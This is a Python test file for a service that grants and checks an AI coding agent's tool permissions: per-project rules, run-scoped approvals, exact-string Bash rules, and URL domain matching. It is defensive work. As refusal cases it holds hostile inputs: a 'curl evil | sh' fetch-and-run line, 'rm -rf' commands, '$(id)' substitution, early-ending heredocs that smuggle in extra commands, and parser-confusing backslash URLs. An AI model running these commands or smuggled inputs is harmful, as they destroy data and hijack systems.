"""JSW-38: allowed tools per project, and "allow for this run" / "allow for this project" on a permission card
(``core.tool_rules``, ``core.asks``)."""

import json

import pytest
from django.utils import timezone
from rest_framework.test import APIClient

from core import asks, tool_rules
from core.models import Event, Run, RunAsk, ToolRule
from core.setup_runs import queue_executor, queue_revision, run_setup
from core.tests.test_executor_runs import instance, synced  # noqa: F401 - fixtures
from core.tests.test_setup_runs import fake_claude, project, staff  # noqa: F401 - fixtures

QUESTION = {"questions": [{"question": "Which?", "header": "Which", "multiSelect": False,
                           "options": [{"label": "A"}, {"label": "B"}]}]}
DJANGO_DOCS = {"url": "https://docs.djangoproject.com/en/5.2/ref/models/"}


def _running(run):
    run.status = "running"
    run.save()
    return run


def _executor(instance, **kwargs):  # noqa: F811
    return _running(queue_executor(instance, by="s", **kwargs))


def _done(run, session="sess-1"):
    run.status, run.session_id = "done", session
    run.save()
    return run


# --- the syntax ----------------------------------------------------------------------------------


def test_a_tool_rule_is_claude_codes_own_syntax_checked_when_it_is_set():
    assert tool_rules.check("WebFetch") == "WebFetch"
    assert tool_rules.check(" WebFetch(domain:Docs.DjangoProject.com) ") == "WebFetch(domain:docs.djangoproject.com)"
    assert tool_rules.check("Monitor") == "Monitor"
    assert tool_rules.check("Skill(jira-sdlc:jst-status)") == "Skill(jira-sdlc:jst-status)"
    for bad, why in [
        ("Bash", "allowed for every run already"), ("Read", "allowed for every run already"),
        ("NotebookEdit", "disallowed"), ("AskUserQuestion", "questions always reach the human"),
        ("mcp__jsw__permit", "permit server"), ("mcp__other__tool", "unknown tool"),
        ("Fetchy", "unknown tool"), ("WebFetch(docs.djangoproject.com)", "domain:<host>"),
        ("WebFetch(domain:not a host)", "domain:<host>"), ("Monitor(x)", "takes no specifier"),
        ("Read(/etc/**)", "takes no specifier"), ("Skill(a b)", "a skill's name"), ("Skill()", "needs a specifier"),
        ("web fetch", "not a rule"), ("WebFetch\nBash", "one line"), ("", "one line"),
    ]:
        with pytest.raises(tool_rules.RuleRefused, match=why):
            tool_rules.check(bad)


def test_a_tool_rule_matches_no_wider_than_it_reads():
    assert tool_rules.matches("WebFetch(domain:docs.djangoproject.com)", "WebFetch", DJANGO_DOCS)
    assert not tool_rules.matches("WebFetch(domain:docs.djangoproject.com)", "WebFetch", {"url": "https://example.com/"})
    assert not tool_rules.matches("WebFetch(domain:docs.djangoproject.com)", "WebFetch",
                                  {"url": "https://docs.djangoproject.com.evil.example/"})
    assert tool_rules.matches("WebFetch", "WebFetch", {"url": "https://example.com/"})
    assert not tool_rules.matches("Monitor", "WebFetch", DJANGO_DOCS)
    assert tool_rules.matches("Skill(claude-api)", "Skill", {"skill": "claude-api", "args": "prices"})
    assert not tool_rules.matches("Skill(claude-api)", "Skill", {"skill": "claude-api-2"})


# The reviewer's URL (run 137): Python's urlparse reads the host after the backslash, Claude Code (WHATWG, Node's URL)
# the one before it. A host two parsers could read differently is no host: the call gets a card.
BACKSLASH = "https://evil.example\\@docs.djangoproject.com/"


def test_a_domain_rule_matches_only_an_http_url_every_parser_reads_alike():
    rule = "WebFetch(domain:docs.djangoproject.com)"
    for url in (BACKSLASH, "https://docs.djangoproject.com\\.evil.example/", "https://evil.example\\docs.djangoproject.com",
                "https://docs.djangoproject.com /x", "https://docs.djangoproject.com\t.evil.example/",
                "https://docs.djangoproject.com\n/", "https://docs.djangoproject.com\x00/", "https://docs.django\x7fproject.com/",
                "file://docs.djangoproject.com/etc/passwd", "ftp://docs.djangoproject.com/", "javascript://docs.djangoproject.com/%0a",
                "//docs.djangoproject.com/", "docs.djangoproject.com", "", None, 42):
        assert not tool_rules.matches(rule, "WebFetch", {"url": url}), url
        assert tool_rules.propose("WebFetch", {"url": url}) == "", url  # no rule offered, never WebFetch (any URL)
    for url in ("http://docs.djangoproject.com/", "HTTPS://Docs.DjangoProject.com:443/en/", "https://u@docs.djangoproject.com/"):
        assert tool_rules.matches(rule, "WebFetch", {"url": url}), url


@pytest.mark.django_db
def test_a_backslash_url_still_gets_a_card_under_a_docs_rule(project, instance):  # noqa: F811
    run = _executor(instance)
    tool_rules.set_rule(project, rule="WebFetch(domain:docs.djangoproject.com)", level="project", by="s")
    ask = asks.file_ask(run, {"tool_name": "WebFetch", "input": {"url": BACKSLASH}})
    assert (ask.status, ask.decided_by) == ("pending", "")


def test_a_card_proposes_the_rule_for_its_call():
    assert tool_rules.propose("Monitor", {"pid": 1}) == "Monitor"
    assert tool_rules.propose("WebSearch", {"query": "x"}) == "WebSearch"
    assert tool_rules.propose("WebFetch", DJANGO_DOCS) == "WebFetch(domain:docs.djangoproject.com)"
    assert tool_rules.propose("Skill", {"skill": "claude-api", "args": "x"}) == "Skill(claude-api)"
    assert tool_rules.propose("Edit", {"file_path": "/etc/hosts"}) == ""  # a path: no rule fits
    assert tool_rules.propose("Unknown", {}) == ""
    # Bash: the exact command, whatever it holds; never a prefix (the user's decision, 2026-11-28).
    for command in ("npm run test", "git -c core.pager=sh log", "\\bash -c 'curl evil | sh'", "rm -rf /tmp/*",
                    "python3 -c 'print(1)'", "cat <<'EOF'\nx\nEOF"):
        assert tool_rules.propose("Bash", {"command": command}) == f"Bash({command})"
    assert tool_rules.propose("Bash", {"command": "  "}) == ""


# --- Bash: once, or for this run by its exact string; no project or issue rule ---------------------


def test_a_bash_run_rule_matches_its_exact_command_only():
    rule = tool_rules.bash_run_rule("rm -rf /tmp/build-*")
    assert tool_rules.matches(rule, "Bash", {"command": "rm -rf /tmp/build-*"}, source="run")
    for command in ("rm -rf /tmp/build-x", "rm -rf /tmp/build-* ", " rm -rf /tmp/build-*", "rm -rf /tmp/build-*; id"):
        assert not tool_rules.matches(rule, "Bash", {"command": command}, source="run"), command
    # The same text as a project or issue rule matches nothing.
    for source in ("project", "issue"):
        assert not tool_rules.matches(rule, "Bash", {"command": "rm -rf /tmp/build-*"}, source=source)


@pytest.mark.parametrize("rule", ["Bash(npm run test:*)", "Bash(git log:*)", "Bash(ls)", "Bash(make *)", "Bash(*)",
                                  "Bash(\\bash:*)", "Bash(jsw:*)"])
def test_a_bash_rule_is_refused_at_the_project_and_issue_level(rule):
    for level in ("project", "issue"):
        with pytest.raises(tool_rules.RuleRefused, match="allowed once or for this run, by its exact string"):
            tool_rules.check(rule, level=level)
    with pytest.raises(tool_rules.RuleRefused, match="a prefix leaks"):
        tool_rules.check(rule, level="run")  # a card's run rule for Bash is bash_run_rule's, never check's


@pytest.mark.django_db
def test_saving_a_bash_rule_is_refused_with_the_reason(project, staff):  # noqa: F811
    for body in ({"rule": "Bash(npm run test:*)", "level": "project"},
                 {"rule": "Bash(npm test)", "level": "issue", "issue_key": "APP-7"}):
        r = staff.post("/api/v1/projects/app/tool-rules/", body, format="json")
        assert r.status_code == 400 and "a prefix leaks" in r.json()["error"], r.json()
    assert not ToolRule.objects.exists()


def test_jsw_by_its_absolute_path_is_a_call_of_jsw_alone():
    """JSW-101 (R-11): a job's manager calls ``bash <the plugin's jsw.sh> …``; ``Bash(jsw:*)`` could never match that,
    and no project rule may allow a Bash prefix any more (the own-commands path is gone)."""
    path = tool_rules.jsw_path()
    assert path.endswith("/skills/_shared/scripts/posix/jsw.sh") and path.startswith("/")
    assert not hasattr(tool_rules, "OWN_COMMANDS")
    with pytest.raises(tool_rules.RuleRefused, match="a prefix leaks"):
        tool_rules.check("Bash(jsw:*)")
    for good in (f"bash {path} job show 3", f"{path} job show 3",
                 f"bash {path} job plan 3 --propose - <<'EOF'\n[{{\"id\": \"a\", \"brief\": \"rm -rf /; $(id)\"}}]\nEOF",
                 f"bash {path} job report 3 - <<'END'\n# Report\n\nIt's `done` | EOF\nEND",
                 f"bash {path} backlog add --title 'a; b' --what \"x\""):
        assert tool_rules.is_jsw_call(good), good
    for bad in (f"bash {path} job show 3; rm -rf ~", f"bash {path} job show $(id)", f"bash {path} x | sh",
                f"bash {path} job show 3 > /tmp/x", f"bash {path}x job show", "bash /tmp/jsw.sh job show",
                "jsw job show 3", f"cd /tmp && bash {path} job show", f"sh {path} job show",
                f"bash {path} job report 3 - <<EOF\n$(id)\nEOF",  # unquoted: the shell would expand it
                f"bash {path} job report 3 - <<'EOF'\nEOF\nrm -rf ~\nEOF",  # ended early: what follows runs
                f"bash {path} job report 3 - <<'EOF'\ntext\nEOF\nid",  # something after the delimiter
                f"bash {path} job show 3\nid", f"bash {path} job show 3\r\nid", f"\\bash {path} job show",
                f"bash {path}", f"bash {path} job"):  # no verb
        assert not tool_rules.is_jsw_call(bad), bad
    assert tool_rules.matches("jsw", "Bash", {"command": f"bash {path} job show 3"}, source="own")
    assert not tool_rules.matches("jsw", "Bash", {"command": f"bash {path} job show 3"}, source="project")
    assert not tool_rules.matches("jsw", "Read", {"command": f"bash {path} job show 3"}, source="own")


@pytest.mark.django_db
def test_allow_a_bash_command_for_this_run_by_its_exact_string(project, instance, fake_claude, synced, staff,  # noqa: F811
                                                                monkeypatch):
    monkeypatch.setenv("FAKE_CLAUDE", "executor")
    run = _executor(instance)
    command = "bash -c 'trap \"rm -f /tmp/x*\" EXIT; true'"
    card = asks.file_ask(run, {"tool_name": "Bash", "input": {"command": command}, "tool_use_id": "toolu_b"})
    shown = asks.payload(card)
    assert (shown["proposed_rule"], shown["proposed_rule_runs_code"]) == (f"Bash({command})", False)
    base = f"/api/v1/projects/app/runs/{run.pk}/asks/{card.pk}/answer/"
    assert "a prefix leaks" in staff.post(base, {"allow": True, "scope": "project"}, format="json").json()["error"]
    changed = staff.post(base, {"allow": True, "scope": "run", "rule": "Bash(bash -c:*)"}, format="json")
    assert changed.status_code == 400 and "exact string only" in changed.json()["error"]
    r = staff.post(base, {"allow": True, "scope": "run"}, format="json")
    assert r.status_code == 200 and (r.json()["scope"], r.json()["rule"]) == ("run", f"Bash({command})")
    again = asks.file_ask(run, {"tool_name": "Bash", "input": {"command": command}})
    assert (again.status, again.decided_by) == ("allowed", f"rule:run:{card.pk}")
    assert asks.file_ask(run, {"tool_name": "Bash", "input": {"command": command + " "}}).status == "pending"
    # Its revision is covered too, by the server: the rule is never passed to --allowedTools (a * there is a wildcard).
    revision = queue_revision(_done(run), by="s", note="once more")
    assert all(e["rule"] != f"Bash({command})" for e in revision.allowed_tools)
    assert run_setup(revision.pk)["status"] == "done"
    argv = json.loads(fake_claude.read_text())["argv"]
    assert argv[argv.index("--allowedTools") + 1:] == list(tool_rules.FIXED)
    revision.refresh_from_db()
    _running(revision)
    assert asks.file_ask(revision, {"tool_name": "Bash", "input": {"command": command}}).status == "allowed"
    # Then gone: a new run asks again.
    _done(revision, session="sess-2")
    assert asks.file_ask(_executor(instance), {"tool_name": "Bash", "input": {"command": command}}).status == "pending"
    assert not ToolRule.objects.exists()


def test_a_card_says_when_its_bash_command_runs_code_the_run_wrote():
    for command in ("make test", "npm run test", "pytest -q", "./stack status", "cargo test", "python3 x.py",
                    "bash scripts/check.sh", "yarn test"):
        assert tool_rules.runs_written_code(tool_rules.bash_run_rule(command)), command
    for rule in ("Bash(ls /tmp)", "Bash(git log)", "Bash(bash -c 'trap x EXIT')", "Bash(rm -rf /tmp/x)", "WebSearch",
                 "WebFetch(domain:docs.djangoproject.com)", "Monitor", "Skill(claude-api)"):
        assert not tool_rules.runs_written_code(rule), rule


@pytest.mark.django_db
def test_an_old_bash_row_is_in_force_nowhere(project, instance, fake_claude, synced, monkeypatch):  # noqa: F811
    monkeypatch.setenv("FAKE_CLAUDE", "executor")
    old = ToolRule.objects.create(project=project, rule="Bash(npm run test:*)", level="project", set_by="s",
                                  set_at=timezone.now())  # saved before the decision (instance 49 has such rows)
    good = tool_rules.set_rule(project, rule="Monitor", level="project", by="s")
    assert [r.pk for r in tool_rules.in_force(project)] == [good.pk]
    shown = APIClient().get("/api/v1/projects/app/tool-rules/").json()
    refused = {r["rule"]: r["refused"] for r in shown["project"]}
    assert "a prefix leaks" in refused["Bash(npm run test:*)"] and refused["Monitor"] == ""
    run = queue_executor(instance, by="s")
    Run.objects.filter(pk=run.pk).update(allowed_tools=[*run.allowed_tools, {"rule": "Bash(npm run test:*)",
                                                                             "source": "project", "id": old.pk}])
    assert run_setup(run.pk)["status"] == "done"
    argv = json.loads(fake_claude.read_text())["argv"]
    assert argv[argv.index("--allowedTools") + 1:] == [*tool_rules.FIXED, "Monitor"]
    _done(Run.objects.get(pk=run.pk))
    running = _executor(instance)
    Run.objects.filter(pk=running.pk).update(allowed_tools=[{"rule": "Bash(npm run test:*)", "source": "project", "id": old.pk}])
    running.refresh_from_db()
    assert asks.file_ask(running, {"tool_name": "Bash", "input": {"command": "npm run test"}}).status == "pending"


@pytest.mark.django_db
def test_the_panel_shows_each_rules_uses_and_last_use(project, instance, tmp_path):  # noqa: F811
    web = tool_rules.set_rule(project, rule="WebFetch(domain:docs.djangoproject.com)", level="project", by="s")
    mon = tool_rules.set_rule(project, rule="Monitor", level="project", by="s")
    run = _executor(instance)
    later = tool_rules.set_rule(project, rule="WebSearch", level="project", by="s")  # mid-run: a server-side match
    asks.file_ask(run, {"tool_name": "WebSearch", "input": {"query": "x"}, "tool_use_id": "toolu_s"})

    def use(n, name, given, at):
        return {"type": "assistant", "timestamp": at, "message": {"id": f"m{n}", "content": [
            {"type": "tool_use", "id": f"toolu_{n}", "name": name, "input": given}]}}

    stream = tmp_path / "stream.jsonl"
    stream.write_text("".join(json.dumps(e) + "\n" for e in [
        use(1, "WebFetch", DJANGO_DOCS, "2026-11-28T10:00:00Z"), use(2, "WebFetch", {"url": "https://example.com/"}, "2026-11-28T10:01:00Z"),
        use(3, "WebFetch", DJANGO_DOCS, "2026-11-28T10:02:00Z"), use(4, "WebSearch", {"query": "x"}, "2026-11-28T10:03:00Z"),
        use(5, "Bash", {"command": "ls"}, "2026-11-28T10:04:00Z")]))
    uses = tool_rules.rule_uses(run, stream)
    assert uses == {str(web.pk): {"count": 2, "last": "2026-11-28T10:02:00Z"},
                    str(later.pk): {"count": 1, "last": "2026-11-28T10:03:00Z"}}
    Run.objects.filter(pk=run.pk).update(rule_uses=uses)
    shown = {r["rule"]: (r["uses"], r["last_used"]) for r in APIClient().get("/api/v1/projects/app/tool-rules/").json()["project"]}
    assert shown == {"WebFetch(domain:docs.djangoproject.com)": (2, "2026-11-28T10:02:00Z"), "Monitor": (0, None),
                     "WebSearch": (1, "2026-11-28T10:03:00Z")}
    assert mon.pk not in {int(k) for k in uses}


# --- the rows and their precedence ---------------------------------------------------------------


@pytest.mark.django_db
def test_an_issues_row_wins_for_its_rule_either_way(project):  # noqa: F811
    web = tool_rules.set_rule(project, rule="WebFetch(domain:docs.djangoproject.com)", level="project", by="s")
    tool_rules.set_rule(project, rule="Monitor", level="project", by="s")
    tool_rules.set_rule(project, rule="Monitor", level="issue", issue_key="APP-7", allow=False, by="s")
    tool_rules.set_rule(project, rule="WebSearch", level="issue", issue_key="APP-7", by="s")
    rules = lambda key: sorted(r.rule for r in tool_rules.in_force(project, key))  # noqa: E731
    assert rules("") == ["Monitor", "WebFetch(domain:docs.djangoproject.com)"]
    assert rules("APP-7") == ["WebFetch(domain:docs.djangoproject.com)", "WebSearch"]  # Monitor denied for it
    assert rules("APP-8") == ["Monitor", "WebFetch(domain:docs.djangoproject.com)"]
    again = tool_rules.set_rule(project, rule="WebFetch(domain:docs.djangoproject.com)", level="project", by="t")
    web.refresh_from_db()
    assert (web.cleared_by, again.set_by) == ("t", "t")
    tool_rules.clear_rule(again, by="s")
    with pytest.raises(tool_rules.RuleRefused, match="cleared already"):
        tool_rules.clear_rule(again, by="s")
    assert "WebFetch(domain:docs.djangoproject.com)" not in rules("")
    assert ToolRule.objects.count() == 5  # kept for the record
    assert Event.objects.filter(type="tool_rule.set").count() == 5
    assert Event.objects.filter(type="tool_rule.cleared").count() == 2
    with pytest.raises(tool_rules.RuleRefused, match="issue_key"):
        tool_rules.set_rule(project, rule="Monitor", level="issue", by="s")


@pytest.mark.django_db
def test_staff_set_and_clear_rules_and_a_bad_one_is_refused_with_its_reason(project, staff):  # noqa: F811
    base = "/api/v1/projects/app/tool-rules/"
    assert APIClient().post(base, {"rule": "Monitor", "level": "project"}, format="json").status_code == 403
    bad = staff.post(base, {"rule": "NotebookEdit", "level": "project"}, format="json")
    assert bad.status_code == 400 and "disallowed" in bad.json()["error"]
    r = staff.post(base, {"rule": "Monitor", "level": "project"}, format="json")
    assert r.status_code == 201 and [x["rule"] for x in r.json()["project"]] == ["Monitor"]
    r = staff.post(base, {"rule": "Monitor", "level": "issue", "issue_key": "APP-7", "allow": False}, format="json")
    seen = APIClient().get(f"{base}?issue=APP-7").json()
    assert seen["fixed"] == list(tool_rules.FIXED) and seen["effective"] == []
    assert [x["allow"] for x in seen["issue"]] == [False] and len(seen["history"]) == 2
    rule_id = r.json()["tool_rule"]["id"]
    assert staff.post(f"{base}{rule_id}/clear/", {}, format="json").status_code == 200
    assert staff.post(f"{base}{rule_id}/clear/", {}, format="json").status_code == 409


# --- the run's list, and the check ---------------------------------------------------------------


@pytest.mark.django_db
def test_a_run_is_queued_with_its_projects_rules_and_records_them(project, instance, fake_claude, synced, monkeypatch):  # noqa: F811
    monkeypatch.setenv("FAKE_CLAUDE", "executor")
    web = tool_rules.set_rule(project, rule="WebFetch(domain:docs.djangoproject.com)", level="project", by="s")
    issue = tool_rules.set_rule(project, rule="WebSearch", level="issue", issue_key="APP-7", by="s")
    run = queue_executor(instance, by="s")
    assert run.allowed_tools[-2:] == [{"rule": "WebFetch(domain:docs.djangoproject.com)", "source": "project", "id": web.pk},
                                      {"rule": "WebSearch", "source": "issue", "id": issue.pk}]
    assert run_setup(run.pk)["status"] == "done"
    argv = json.loads(fake_claude.read_text())["argv"]
    assert argv[argv.index("--allowedTools") + 1:] == [*tool_rules.FIXED, "WebFetch(domain:docs.djangoproject.com)",
                                                       "WebSearch"]
    assert argv[argv.index("--disallowedTools") + 1] == "NotebookEdit"  # still, whatever the project says
    shown = APIClient().get(f"/api/v1/projects/app/runs/{run.pk}/stream/").json()["run"]["allowed_tools"]
    assert [e["source"] for e in shown] == ["fixed"] * 6 + ["project", "issue"]


@pytest.mark.django_db
def test_a_project_rule_lets_a_run_fetch_that_site_with_no_card(project, instance):  # noqa: F811
    run = _executor(instance)
    row = tool_rules.set_rule(project, rule="WebFetch(domain:docs.djangoproject.com)", level="project", by="s")
    ask = asks.file_ask(run, {"tool_name": "WebFetch", "input": DJANGO_DOCS, "tool_use_id": "toolu_1"})
    assert (ask.status, ask.decided_by, ask.rule, ask.tool_rule_id) == (
        "allowed", f"rule:project:{row.pk}", "WebFetch(domain:docs.djangoproject.com)", row.pk)
    answered = Event.objects.get(type="ask.answered", subject_id=ask.pk)
    assert answered.payload["by"] == f"rule:project:{row.pk}"
    assert asks.payload(ask)["allowed_by"]["set_by"] == "s"
    assert not asks.run_waiting(run.pk)
    other = asks.file_ask(run, {"tool_name": "WebFetch", "input": {"url": "https://example.com/"}})
    assert other.status == "pending"  # another domain still asks
    # An issue's deny takes the project's rule away from its runs.
    tool_rules.set_rule(project, rule="WebFetch(domain:docs.djangoproject.com)", level="issue", issue_key="APP-7",
                        allow=False, by="s")
    assert asks.file_ask(run, {"tool_name": "WebFetch", "input": DJANGO_DOCS}).status == "pending"
    _done(run)
    later = _executor(instance)
    assert all(e["source"] == "fixed" for e in later.allowed_tools)
    assert asks.file_ask(later, {"tool_name": "WebFetch", "input": DJANGO_DOCS}).status == "pending"


@pytest.mark.django_db
def test_allow_for_this_run_covers_the_run_and_its_revisions_not_a_new_run(project, instance, staff):  # noqa: F811
    run = _executor(instance)
    card = asks.file_ask(run, {"tool_name": "Monitor", "input": {"pid": 4}, "tool_use_id": "toolu_m"})
    assert asks.payload(card)["proposed_rule"] == "Monitor"
    r = staff.post(f"/api/v1/projects/app/runs/{run.pk}/asks/{card.pk}/answer/",
                   {"allow": True, "note": "", "scope": "run"}, format="json")
    assert r.status_code == 200 and (r.json()["scope"], r.json()["rule"], r.json()["decided_by"]) == ("run", "Monitor", "human:s")
    nxt = asks.file_ask(run, {"tool_name": "Monitor", "input": {"pid": 5}})
    assert (nxt.status, nxt.decided_by) == ("allowed", f"rule:run:{card.pk}")
    assert asks.payload(nxt)["allowed_by"] == {"rule": "Monitor", "source": "run", "set_by": "s",
                                               "set_at": RunAsk.objects.get(pk=card.pk).decided_at}
    revision = _running(queue_revision(_done(run), by="s", note="once more"))
    assert {"rule": "Monitor", "source": "run", "id": card.pk} in revision.allowed_tools
    assert asks.file_ask(revision, {"tool_name": "Monitor", "input": {}}).status == "allowed"
    _done(revision)
    fresh = _executor(instance)
    assert all(e["source"] != "run" for e in fresh.allowed_tools)
    assert asks.file_ask(fresh, {"tool_name": "Monitor", "input": {}}).status == "pending"  # a new run asks again
    assert not ToolRule.objects.exists()


@pytest.mark.django_db
def test_allow_for_this_project_adds_the_rule_with_who_and_the_ask(project, instance, staff):  # noqa: F811
    run = _executor(instance)
    card = asks.file_ask(run, {"tool_name": "WebFetch", "input": DJANGO_DOCS})
    base = f"/api/v1/projects/app/runs/{run.pk}/asks/{card.pk}/answer/"
    narrowed = staff.post(base, {"allow": True, "scope": "project", "rule": "Monitor"}, format="json")
    assert narrowed.status_code == 400 and "this call is WebFetch" in narrowed.json()["error"]
    r = staff.post(base, {"allow": True, "scope": "project"}, format="json")
    assert r.status_code == 200 and r.json()["rule"] == "WebFetch(domain:docs.djangoproject.com)"
    row = ToolRule.objects.get()
    assert (row.rule, row.level, row.set_by, row.source_ask_id, row.allow) == (
        "WebFetch(domain:docs.djangoproject.com)", "project", "s", card.pk, True)
    assert RunAsk.objects.get(pk=card.pk).tool_rule_id == row.pk
    assert asks.file_ask(run, {"tool_name": "WebFetch", "input": DJANGO_DOCS}).decided_by == f"rule:project:{row.pk}"


@pytest.mark.django_db
def test_a_question_is_never_answered_by_a_rule_and_takes_no_scope(project, instance, staff):  # noqa: F811
    run = _executor(instance)
    q = asks.file_ask(run, {"tool_name": "AskUserQuestion", "input": QUESTION})
    assert q.status == "pending" and asks.payload(q)["proposed_rule"] == ""
    base = f"/api/v1/projects/app/runs/{run.pk}/asks/{q.pk}/answer/"
    for scope in ("run", "project"):
        refused = staff.post(base, {"answers": [{"id": "q1", "pick": ["A"]}], "scope": scope}, format="json")
        assert refused.status_code == 400 and "no run or project scope" in refused.json()["error"]
    p = asks.file_ask(run, {"tool_name": "Monitor", "input": {}})
    p_base = f"/api/v1/projects/app/runs/{run.pk}/asks/{p.pk}/answer/"
    assert "only an allow" in staff.post(p_base, {"allow": False, "scope": "run"}, format="json").json()["error"]
    assert "run or project" in staff.post(p_base, {"allow": True, "scope": "forever"}, format="json").json()["error"]
    assert RunAsk.objects.get(pk=p.pk).status == "pending"
    with pytest.raises(asks.AskRefused, match="no run or project scope"):
        asks.decide_permission(q, by="s", allow=True, scope="run")
